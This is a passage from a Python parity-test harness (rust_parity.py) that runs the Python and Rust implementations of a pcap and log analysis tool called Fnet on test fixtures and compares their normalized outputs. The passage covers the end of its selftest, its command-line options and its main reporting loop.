        "任务 ID: abcdef0123456789\n"
        "开始时间: 2026-01-01T10:00:00\n"
        "============================================================\n"
        "\n"
        "10:00:01 [*] 开始分析: /tmp/home-x/cache/jobs/abcdef0123456789\n"
        "10:00:02 [+] 结果已保存: /tmp/home-x/cache/jobs/abcdef0123456789/out.bin\n"
        "2026-01-01T10:00:03 done\n")
    report_rs = (
        "Fnet 分析报告\n"
        "============================================================\n"
        "任务 ID: 9999999999999999\n"
        "开始时间: 2026-02-02T11:11:11\n"
        "============================================================\n"
        "\n"
        "23:59:59 [*] 开始分析: /tmp/home-y/cache/jobs/9999999999999999\n"
        "23:59:59 [+] 结果已保存: /tmp/home-y/cache/jobs/9999999999999999/out.bin\n"
        "2026-02-02T11:11:12 done\n")
    norm_py = normalize_report_lines(
        report_py, job_id="abcdef0123456789",
        output_dir=Path("/tmp/home-x/cache/jobs/abcdef0123456789"),
        home=Path("/tmp/home-x"))
    norm_rs = normalize_report_lines(
        report_rs, job_id="9999999999999999",
        output_dir=Path("/tmp/home-y/cache/jobs/9999999999999999"),
        home=Path("/tmp/home-y"))
    check(norm_py == norm_rs and norm_py,
          "report normalization should ignore header/timestamps/paths")
    check(norm_py[0] == "[*] 开始分析: <OUT>",
          "report output dir should be replaced by <OUT>")

    # 9. JSON parsing tolerates leading noise and rejects garbage.
    data, error = parse_json_payload('noise line\n{"ok": true, "count": 2}\n')
    check(error == "" and data == {"ok": True, "count": 2},
          "JSON parser should skip leading noise")
    data, error = parse_json_payload("not json")
    check(data is None and error, "invalid JSON should be rejected")

    # 10. Command construction matches the CLI contract.
    cmd = build_command("rust", Path("/tmp/a.pcap"),
                        ["checkBox_10", "checkBox_30"],
                        ["python3", "-m", "fnet"],
                        Path("/tmp/fnet-rs"))
    check(cmd == ["/tmp/fnet-rs", "-C", "/tmp/a.pcap", "--features",
                  "checkBox_10,checkBox_30", "--json"],
          "rust command must match the CLI contract")

    print(f"selftest OK: {checks} checks passed")
    return 0


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="rust_parity.py",
        description="Fnet Python 与 Rust 实现的差分测试（parity harness）",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "默认矩阵：tests/data 下每个 *.pcap 跑默认功能 + 夹具相关功能，"
            "若干小夹具追加 --all 全量功能，另加一个合成日志夹具的日志功能。\n"
            "所有子进程使用独立临时 FNET_HOME，不污染真实 ~/.cache/fnet。\n"
            "退出码：0=全部 PASS，1=存在 DIFF/ERROR，2=配置/夹具/二进制缺失。"
        ),
    )
    parser.add_argument("--rust-bin", default=str(DEFAULT_RUST_BIN),
                        help="Rust 二进制路径（默认 rust/target/release/fnet-rs）")
    parser.add_argument("--python", default=DEFAULT_PYTHON,
                        help='Python 命令（默认 "python3 -m fnet"）')
    parser.add_argument("--fixtures", default=str(DEFAULT_FIXTURES),
                        help="夹具目录、文件、通配符或逗号分隔列表"
                             "（默认 tests/data）")
    parser.add_argument("--features", default="",
                        help="覆盖抓包夹具的功能集：all、default 或逗号分隔的"
                             "复选框/处理器（默认使用内置矩阵）")
    parser.add_argument("--log-features", default=DEFAULT_LOG_FEATURES,
                        help="日志夹具使用的功能集（默认 "
                             + DEFAULT_LOG_FEATURES + "）")
    parser.add_argument("--log-fixture", default="",
                        help="额外指定的日志夹具（替代内置合成日志夹具）")
    parser.add_argument("--no-log-fixture", action="store_true",
                        help="不生成/运行内置合成日志夹具")
    parser.add_argument("--all-fixtures", default=DEFAULT_ALL_FIXTURES,
                        help="追加 --all 全量测试的小夹具名，逗号分隔"
                             "（默认 " + DEFAULT_ALL_FIXTURES + "）")
    parser.add_argument("--no-all-pass", action="store_true",
                        help="不运行 --all 全量夹具用例")
    parser.add_argument("--python-only", action="store_true",
                        help="只运行 Python 侧（冒烟模式）")
    parser.add_argument("--rust-only", action="store_true",
                        help="只运行 Rust 侧")
    parser.add_argument("--json-out", default="",
                        help="可选：将 JSON 摘要写入指定路径")
    parser.add_argument("--verbose", action="store_true",
                        help="打印完整命令、stderr 与详细对比信息")
    parser.add_argument("--max-findings", type=int, default=0,
                        help="每个用例最多比较前 N 条规范化 findings"
                             "（0=不限制，默认 0）")
    parser.add_argument("--max-diffs", type=int, default=5,
                        help="每个用例最多显示/记录前 N 条差异（默认 5）")
    parser.add_argument("--compare-report", action="store_true",
                        help="同时比较规范化后的 report.txt 日志行")
    parser.add_argument("--timeout", type=float, default=300.0,
                        help="单侧单用例超时秒数（默认 300）")
    parser.add_argument("--dry-run", "--list-cases", dest="dry_run",
                        action="store_true",
                        help="只列出计划运行的用例，不执行")
    parser.add_argument("--selftest", action="store_true",
                        help="运行归一化/比较逻辑自检后退出")
    return parser


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    if args.selftest:
        try:
            return selftest()
        except AssertionError as exc:
            print(f"selftest FAILED: {exc}", file=sys.stderr)
            return 1
    if args.max_findings < 0:
        parser.error("--max-findings 不能为负数")
    if args.max_diffs < 0:
        parser.error("--max-diffs 不能为负数")
    if args.python_only and args.rust_only:
        parser.error("--python-only 与 --rust-only 不能同时使用")
    mode = ("python-only" if args.python_only
            else "rust-only" if args.rust_only else "both")
    args.mode = mode

    try:
        python_cmd = shlex.split(args.python)
    except ValueError as exc:
        print(f"无法解析 --python: {exc}", file=sys.stderr)
        return 2
    if not python_cmd:
        print("--python 不能为空", file=sys.stderr)
        return 2

    rust_bin = Path(args.rust_bin).expanduser()
    if not rust_bin.is_absolute():
        candidate = Path.cwd() / rust_bin
        rust_bin = candidate if candidate.exists() else ROOT / rust_bin
    rust_available = rust_bin.is_file() and os.access(str(rust_bin), os.X_OK)
    rust_problem = ""
    if not rust_bin.exists():
        rust_problem = f"Rust 二进制不存在: {rust_bin}"
    elif not rust_bin.is_file():
        rust_problem = f"Rust 二进制路径不是文件: {rust_bin}"
    elif not os.access(str(rust_bin), os.X_OK):
        rust_problem = f"Rust 二进制不可执行: {rust_bin}"

    pcaps, logs, missing = resolve_fixtures(args.fixtures)
    if missing:
        print("[parity] 忽略不存在的夹具: " + ", ".join(missing),
              file=sys.stderr)
    if not pcaps and not logs and not args.log_fixture:
        print(f"没有找到任何夹具（--fixtures {args.fixtures}）", file=sys.stderr)
        return 2

    work_root = Path(tempfile.mkdtemp(prefix="fnet-parity-"))
    try:
        try:
            cases = build_cases(args, pcaps, logs, work_root)
        except SystemExit as exc:
            print(str(exc), file=sys.stderr)
            return 2
        if not cases:
            print("没有可运行的用例", file=sys.stderr)
            return 2

        if args.dry_run:
            print(f"计划用例: {len(cases)} 个（模式 {mode}）")
            for index, case in enumerate(cases, 1):
                print(f"{index:>3d}. [{case.group}] {case.name} "
                      f"({case.kind}) <- {case.input_path}")
                print(f"      features: {','.join(case.features)}")
            if args.json_out:
                write_json_summary(args.json_out, {
                    "generated": time.strftime("%Y-%m-%dT%H:%M:%S"),
                    "dry_run": True,
                    "mode": mode,
                    "python_cmd": python_cmd,
                    "rust_bin": str(rust_bin),
                    "rust_missing": not rust_available,
                    "cases": [{"name": case.name, "input": str(case.input_path),
                               "kind": case.kind, "group": case.group,
                               "features": case.features} for case in cases],
                    "summary": {"total": len(cases)},
                })
            return 0

        need_rust = mode in ("both", "rust-only")
        if need_rust and not rust_available:
            message = (f"{rust_problem}；请先构建（cd rust && cargo build "
                       f"--release），或使用 --python-only 仅运行 Python 侧。")
            print(f"[parity] {message}", file=sys.stderr)
            results = []
            for case in cases:
                results.append({
                    "name": case.name,
                    "input": str(case.input_path),
                    "kind": case.kind,
                    "group": case.group,
                    "features": list(case.features),
                    "status": "MISSING",
                    "note": rust_problem,
                    "diffs_total": 1,
                    "diffs": [{"type": "binary_missing",
                               "detail": rust_problem}],
                    "python": None,
                    "rust": None,
                    "seconds": {"python": None, "rust": None},
                })
            print(render_table(results, mode))
            if args.json_out:
                write_json_summary(args.json_out, {
                    "generated": time.strftime("%Y-%m-%dT%H:%M:%S"),
                    "mode": mode,
                    "python_cmd": python_cmd,
                    "rust_bin": str(rust_bin),
                    "rust_missing": True,
                    "error": rust_problem,
                    "cases": results,
                    "summary": {"total": len(results), "pass": 0, "diff": 0,
                                "missing": len(results), "error": 0},
                })
            return 2

        results: list[dict] = []
        total = len(cases)
        for index, case in enumerate(cases, 1):
            print(f"[parity] {index}/{total} {case.name} "
                  f"({len(case.features)} 功能)", file=sys.stderr, flush=True)
            result = evaluate_case(case, args, python_cmd,
                                   rust_bin if rust_available else None,
                                   work_root, verbose=args.verbose)
            results.append(result)
            if args.verbose:
                print(f"[parity]   -> {result['status']} "
                      f"py={_fmt_seconds(result['seconds'].get('python'))} "
                      f"rs={_fmt_seconds(result['seconds'].get('rust'))}",
                      file=sys.stderr, flush=True)

        print()
        print(render_table(results, mode))
        details = render_case_details(results, max(1, args.max_diffs),
                                      verbose=args.verbose)
        if details:
            print()
            print("\n".join(details))

        summary = {
            "total": len(results),
            "pass": sum(1 for item in results if item["status"] == "PASS"),
            "diff": sum(1 for item in results if item["status"] == "DIFF"),
            "missing": sum(1 for item in results if item["status"] == "MISSING"),
            "error": sum(1 for item in results if item["status"] == "ERROR"),
        }
        print()
        print(f"[parity] total={summary['total']} pass={summary['pass']} "
              f"diff={summary['diff']} missing={summary['missing']} "
              f"error={summary['error']}")

        if args.json_out:
            public_cases = [{key: value for key, value in item.items()
                             if not key.startswith("_")}
                            for item in results]
            write_json_summary(args.json_out, {
                "generated": time.strftime("%Y-%m-%dT%H:%M:%S"),
                "mode": mode,
                "python_cmd": python_cmd,
                "rust_bin": str(rust_bin),
                "rust_missing": False,
                "fixtures": str(args.fixtures),
                "compare_report": bool(args.compare_report),
                "max_findings": args.max_findings,
                "cases": public_cases,
                "summary": summary,
            })
            print(f"[parity] JSON 摘要已写入 {args.json_out}")

        if summary["diff"] or summary["error"] or summary["missing"]:
            return 1
        return 0
    finally:
        shutil.rmtree(work_root, ignore_errors=True)


if __name__ == "__main__":  # pragma: no cover
    raise SystemExit(main())
